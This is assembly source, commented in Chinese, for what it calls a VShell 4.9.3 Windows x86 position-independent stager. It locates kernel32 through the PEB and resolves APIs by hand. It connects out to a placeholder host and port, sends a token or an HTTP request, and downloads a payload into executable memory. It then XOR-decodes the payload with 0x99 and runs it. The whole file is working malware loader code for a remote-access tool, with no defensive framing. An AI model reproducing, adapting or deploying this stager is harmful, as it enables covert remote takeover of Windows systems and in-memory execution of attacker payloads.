; VShell 4.9.3 自研 Windows x86 PIC stager（纯内存执行版，与 sc64 同机制）
; 编译：nasm -f bin -DPLAT=w32 [-DWS] -o out.bin sc32.asm

BITS 32

%ifndef PLAT
%define PLAT w32
%endif
%ifidn PLAT, w64
%define TOK 'w64   '
%define CODE 'w64'
%else
%define TOK 'w32   '
%define CODE 'w32'
%endif

; ebp 负偏移局部（保存寄存器 ebx/esi/edi 占 ebp-4..ebp-12）
%define L_PIC     -0x20
%define A_LL      -0x24
%define A_GPA     -0x28
%define A_VA      -0x2C
%define A_SLEEP   -0x30
%define A_WSA     -0x34
%define A_SOCK    -0x38
%define A_CONN    -0x3C
%define A_SEND    -0x40
%define A_RECV    -0x44
%define A_CLOSE   -0x48
%define A_GHBN    -0x4C

%define L_SOCK    -0x50
%define L_IP      -0x54
%define L_BUF     -0x58
%define L_TOTAL   -0x5C
%define L_BODYPTR -0x60
%define L_BODYLEN -0x64
%define L_HMOD    -0x68
%define L_KBASE   -0x6C
%define L_REQST   -0x70
%define L_HDR     -0x74
%define L_WSA     -0x300     ; -0x300..-0x100
%define L_SIN     -0x340     ; 16B
%define L_REQ     -0x1200    ; 2KB 区域（-0x1200..-0x900）
%define STACK_ALLOC 0x1300

%macro LEA_EBP 2            ; %1 = 目标寄存器, %2 = 标签（PIC 地址）
    mov %1, [ebp + L_PIC]
    lea %1, [%1 + (%2 - sc_base)]
%endmacro

%macro RESK 2
    mov ebx, [ebp + L_KBASE]
    LEA_EBP esi, %2
    call resolve_export32
    mov [ebp + %1], eax
%endmacro

%macro RESW 2
    LEA_EBP eax, %2
    push eax
    push dword [ebp + L_HMOD]
    call dword [ebp + A_GPA]
    mov [ebp + %1], eax
%endmacro

_start:
    call sc_base
sc_base:
    pop eax
    push ebp
    mov ebp, esp
    push ebx
    push esi
    push edi
    sub esp, STACK_ALLOC
    and esp, -16
    mov [ebp + L_PIC], eax

    ; ---- 找第一个导出 LoadLibraryA 的模块（kernel32） ----
    mov eax, [fs:0x30]
    mov eax, [eax+0x0c]
    mov esi, [eax+0x14]         ; InMemoryOrder Flink
.kw:
    mov eax, [esi+0x10]
    test eax, eax
    jz .kn
    mov [ebp + L_BUF], esi      ; 暂用 L_BUF 存 Flink
    mov ebx, eax
    LEA_EBP esi, s_LoadLibraryA
    call resolve_export32
    mov esi, [ebp + L_BUF]      ; 恢复 Flink
    test eax, eax
    jnz .kfound
.kn:
    mov esi, [esi]
    jmp .kw

.kfound:
    mov [ebp + L_KBASE], ebx    ; resolve_export32 保留 ebx，当前 ebx 即找到的 kernel32 基址

    RESK A_LL,    s_LoadLibraryA
    RESK A_GPA,   s_GetProcAddress
    RESK A_VA,    s_VirtualAlloc
    RESK A_SLEEP, s_Sleep

    LEA_EBP eax, ws2name
    push eax
    call dword [ebp + A_LL]
    test eax, eax
    jz finish
    mov [ebp + L_HMOD], eax     ; ws2_32 handle

    RESW A_WSA,   s_WSAStartup
    RESW A_SOCK,  s_socket
    RESW A_CONN,  s_connect
    RESW A_SEND,  s_send
    RESW A_RECV,  s_recv
    RESW A_CLOSE, s_closesocket
    RESW A_GHBN,  s_gethostbyname

    lea eax, [ebp + L_WSA]
    push eax
    push 0x0202
    call dword [ebp + A_WSA]
    test eax, eax
    jnz finish

    ; gethostbyname(host_ph) → IPv4 4 字节（32 位 hostent: h_addr_list 在偏移 12）
    LEA_EBP eax, host_ph
    push eax
    call dword [ebp + A_GHBN]
    test eax, eax
    jz finish
    mov eax, [eax+12]
    test eax, eax
    jz finish
    mov eax, [eax]
    test eax, eax
    jz finish
    mov eax, [eax]
    mov [ebp + L_IP], eax

.conn_retry:
    push 6
    push 1
    push 2
    call dword [ebp + A_SOCK]
    cmp eax, -1
    je .retry_sleep
    mov [ebp + L_SOCK], eax

    lea edi, [ebp + L_SIN]
    xor eax, eax
    mov dword [edi], eax
    mov dword [edi+4], eax
    mov dword [edi+8], eax
    mov dword [edi+12], eax
    mov word [edi], 2
    mov edx, [ebp + L_PIC]
    mov ax, [edx + (port_ph - sc_base)]
    mov [edi+2], ax
    mov eax, [ebp + L_IP]
    mov [edi+4], eax

    push 16
    lea eax, [ebp + L_SIN]
    push eax
    push dword [ebp + L_SOCK]
    call dword [ebp + A_CONN]
    test eax, eax
    jz .connected

    push dword [ebp + L_SOCK]
    call dword [ebp + A_CLOSE]
.retry_sleep:
    push 10000
    call dword [ebp + A_SLEEP]
    jmp .conn_retry

.connected:
%ifdef WS
    lea ebx, [ebp + L_REQ]
    mov [ebp + L_REQST], ebx
    mov edi, ebx
    LEA_EBP esi, s_get
    call str_append32
    LEA_EBP esi, code_str
    call str_append32
    LEA_EBP esi, s_andh
    call str_append32
    LEA_EBP esi, host_ph
    call str_append32
    LEA_EBP esi, s_twsp
    call str_append32
    mov edx, [ebp + L_PIC]
    movzx eax, word [edx + (port_ph - sc_base)]
    rol ax, 8
    movzx eax, ax
    call append_num32
    LEA_EBP esi, s_http
    call str_append32
    LEA_EBP esi, host_ph
    call str_append32
    mov byte [edi], ':'
    inc edi
    mov edx, [ebp + L_PIC]
    movzx eax, word [edx + (port_ph - sc_base)]
    rol ax, 8
    movzx eax, ax
    call append_num32
    LEA_EBP esi, s_ua
    call str_append32

    mov eax, edi
    sub eax, [ebp + L_REQST]
    push 0
    push eax
    push dword [ebp + L_REQST]
    push dword [ebp + L_SOCK]
    call dword [ebp + A_SEND]
    test eax, eax
    jle fail_close
%else
    push 0
    push 6
    LEA_EBP eax, token6
    push eax
    push dword [ebp + L_SOCK]
    call dword [ebp + A_SEND]
    cmp eax, 6
    jl fail_close

    push 0
    push 2
    LEA_EBP eax, port_ph
    push eax
    push dword [ebp + L_SOCK]
    call dword [ebp + A_SEND]
    cmp eax, 2
    jl fail_close

    LEA_EBP esi, host_ph        ; esi 游标（send 是系统 API 保留 esi）
    mov ebx, 8                  ; ebx 计数（send 保留 ebx）
.send_h:
    push 0
    push 4
    push esi
    push dword [ebp + L_SOCK]
    call dword [ebp + A_SEND]
    test eax, eax
    jle fail_close
    add esi, 4
    dec ebx
    jnz .send_h
%endif

    push 0x40
    push 0x3000
    push 0x1c9c380
    push 0
    call dword [ebp + A_VA]
    test eax, eax
    jz fail_close
    mov [ebp + L_BUF], eax
    mov dword [ebp + L_TOTAL], 0

.recv_loop:
    mov eax, [ebp + L_BUF]
    add eax, [ebp + L_TOTAL]
    push 0
    push 0x64000
    push eax
    push dword [ebp + L_SOCK]
    call dword [ebp + A_RECV]
    test eax, eax
    jle .recv_done
    mov edx, [ebp + L_TOTAL]
    add edx, eax
    mov [ebp + L_TOTAL], edx
    cmp edx, 0x1c00000
    jb .recv_loop

.recv_done:
    push dword [ebp + L_SOCK]
    call dword [ebp + A_CLOSE]

    mov eax, [ebp + L_TOTAL]
    test eax, eax
    jz finish

%ifdef WS
    mov esi, [ebp + L_BUF]      ; buf
    mov ecx, [ebp + L_TOTAL]    ; total
    cmp ecx, 4
    jb finish
    xor edx, edx                ; i
.hscan:
    mov eax, ecx
    sub eax, 4
    cmp edx, eax
    ja finish
    cmp byte [esi + edx], 0x0d
    jne .hnext
    cmp byte [esi + edx + 1], 0x0a
    jne .hnext
    cmp byte [esi + edx + 2], 0x0d
    jne .hnext
    cmp byte [esi + edx + 3], 0x0a
    jne .hnext
    lea ebx, [edx + 4]          ; ebx = 头部长度（body 偏移）
    jmp .hfound
.hnext:
    inc edx
    jmp .hscan
.hfound:
    mov [ebp + L_HDR], ebx
    mov edi, esi
    mov ecx, ebx
    LEA_EBP esi, s_cl
    call find_ci32
    mov ecx, [ebp + L_TOTAL]
    sub ecx, [ebp + L_HDR]      ; ecx = 可用 body 字节数
    test eax, eax
    jz .use_avail
    lea esi, [eax + 15]
.sk:
    mov al, [esi]
    cmp al, ' '
    je .skn
    cmp al, 9
    je .skn
    jmp .dig_start
.skn:
    inc esi
    jmp .sk
.dig_start:
    xor edx, edx
.digl:
    movzx eax, byte [esi]
    sub eax, '0'
    cmp eax, 9
    ja .digdone
    imul edx, edx, 10
    add edx, eax
    inc esi
    jmp .digl
.digdone:
    cmp edx, ecx
    jbe .body_ready
.use_avail:
    mov edx, ecx
.body_ready:
    ; body 前移复制到页对齐的 L_BUF 起点（保证 RDI 入口基址对齐），ecx/esi/edi 下方会重载
    mov ecx, edx                ; blen
    mov esi, [ebp + L_BUF]
    add esi, [ebp + L_HDR]      ; src = buf + 头长
    mov edi, [ebp + L_BUF]      ; dst = 页对齐基址
    mov [ebp + L_BODYPTR], edi
    mov [ebp + L_BODYLEN], edx
    cld
    rep movsb
%else
    mov eax, [ebp + L_BUF]
    mov [ebp + L_BODYPTR], eax
    mov eax, [ebp + L_TOTAL]
    mov [ebp + L_BODYLEN], eax
%endif

    ; ---- XOR 0x99 ----
    mov edi, [ebp + L_BODYPTR]
    mov ecx, [ebp + L_BODYLEN]
    test ecx, ecx
    jz finish
    xor edx, edx
.xor_loop:
    xor byte [edi + edx], 0x99
    inc edx
    cmp edx, ecx
    jb .xor_loop

    ; ---- 内存执行首地址 ----
    mov eax, [ebp + L_BODYPTR]
    call eax
    jmp finish

fail_close:
    push dword [ebp + L_SOCK]
    call dword [ebp + A_CLOSE]
finish:
    lea esp, [ebp - 12]
    pop edi
    pop esi
    pop ebx
    pop ebp
    ret

%ifndef EXTRA_PAD
%define EXTRA_PAD 0
%endif
times EXTRA_PAD db 0

; ---- resolve_export32: ebx=模块基址, esi=函数名 → eax（保留全部寄存器） ----
resolve_export32:
    push ebp
    mov ebp, esp
    pushad
    sub esp, 0x20
    mov eax, [ebx+0x3c]
    mov ecx, [ebx+eax+0x78]
    test ecx, ecx
    jz .fail
    add ecx, ebx
    mov edx, [ecx+0x18]
    mov [esp+0], edx
    mov edx, [ecx+0x20]
    add edx, ebx
    mov [esp+4], edx
    mov edx, [ecx+0x24]
    add edx, ebx
    mov [esp+8], edx
    mov edx, [ecx+0x1c]
    add edx, ebx
    mov [esp+12], edx
    mov dword [esp+16], 0
.loop:
    mov edx, [esp+16]
    cmp edx, [esp+0]
    jae .fail
    mov ecx, [esp+4]
    mov eax, [ecx + edx*4]
    add eax, ebx
    mov ecx, esi
.cmp:
    mov dl, [eax]
    cmp dl, [ecx]
    jne .next
    test dl, dl
    jz .found
    inc eax
    inc ecx
    jmp .cmp
.next:
    inc dword [esp+16]
    jmp .loop
.found:
    mov edx, [esp+16]
    mov ecx, [esp+8]
    movzx edx, word [ecx + edx*2]
    mov ecx, [esp+12]
    mov eax, [ecx + edx*4]
    add eax, ebx
    jmp .ret
.fail:
    xor eax, eax
.ret:
    add esp, 0x20
    mov [esp+28], eax
    popad
    pop ebp
    ret

; ---- str_append32: esi=src, edi=dst（更新 edi） ----
str_append32:
    mov al, [esi]
    test al, al
    jz .done
    mov [edi], al
    inc esi
    inc edi
    jmp str_append32
.done:
    ret

; ---- append_num32: eax=value, edi=dst（更新 edi） ----
append_num32:
    push ebx
    sub esp, 0x20
    xor ebx, ebx
    mov ecx, 10
.loop:
    xor edx, edx
    div ecx
    add dl, '0'
    mov [esp + ebx], dl
    inc ebx
    test eax, eax
    jnz .loop
.out:
    dec ebx
    mov al, [esp + ebx]
    mov [edi], al
    inc edi
    test ebx, ebx
    jnz .out
    add esp, 0x20
    pop ebx
    ret

; ---- find_ci32: edi=hay, ecx=len, esi=needle → eax（pushad 保留） ----
find_ci32:
    push ebp
    mov ebp, esp
    pushad
    sub esp, 0x20
    mov [esp+0], edi            ; hay
    mov [esp+4], ecx            ; haylen
    mov [esp+8], esi            ; needle
    mov dword [esp+12], 0       ; i
    mov dword [esp+16], 0       ; plen
.plen_loop:
    mov eax, [esp+8]
    mov edx, [esp+16]
    cmp byte [eax + edx], 0
    je .plen_done
    inc dword [esp+16]
    jmp .plen_loop
.plen_done:
    mov eax, [esp+16]
    test eax, eax
    jz .none
    cmp [esp+4], eax            ; haylen < plen → none
    jb .none
.outer:
    mov eax, [esp+4]
    sub eax, [esp+16]           ; maxStart = haylen - plen
    mov edx, [esp+12]
    cmp edx, eax
    ja .none
    ; 比较 hay+i 与 needle 的前 plen 字节
    mov dword [esp+20], 0       ; j = 0
.inner:
    mov eax, [esp+20]
    cmp eax, [esp+16]
    je .hit
    ; 外层索引与指针都从栈/寄存器清晰读取（edx/ecx 为字节指针，dl/al 为字节）
    mov edx, [esp+12]
    add edx, [esp+0]            ; hay + i
    mov ecx, edx                ; ecx = hay+i
    mov eax, [esp+20]           ; j
    mov dl, [ecx + eax]         ; hay[i+j]
    mov ecx, [esp+8]
    mov al, [ecx + eax]         ; needle[j]
    cmp dl, al
    jne .next
    inc dword [esp+20]
    jmp .inner
.hit:
    mov eax, [esp+0]
    add eax, [esp+12]
    jmp .ret
.next:
    inc dword [esp+12]
    jmp .outer
.none:
    xor eax, eax
.ret:
    add esp, 0x20
    mov [esp+28], eax
    popad
    pop ebp
    ret

align 8, db 0
token6:     db TOK
host_ph:    db 1,1,1,1, 9,9,9,9, 3,3,3,3, 4,4,4,4, 5,5,5,5, 6,6,6,6, 7,7,7,7, 8,8,8,8
port_ph:    dw 0x03d9
code_str:   db CODE, 0
ws2name:    db "ws2_32.dll", 0
s_LoadLibraryA: db "LoadLibraryA", 0
s_GetProcAddress: db "GetProcAddress", 0
s_VirtualAlloc: db "VirtualAlloc", 0
s_Sleep:    db "Sleep", 0
s_WSAStartup: db "WSAStartup", 0
s_socket:   db "socket", 0
s_connect:  db "connect", 0
s_send:     db "send", 0
s_recv:     db "recv", 0
s_closesocket: db "closesocket", 0
s_gethostbyname: db "gethostbyname", 0
s_get:  db "GET /?a=", 0
s_andh: db "&h=", 0
s_twsp: db "&t=ws_&p=", 0
s_http: db " HTTP/1.1", 13, 10, "Host: ", 0
s_ua:   db 13, 10, "User-Agent: Mozilla/5.0", 13, 10, "Connection: close", 13, 10, 13, 10, 0
s_cl:   db "content-length:", 0
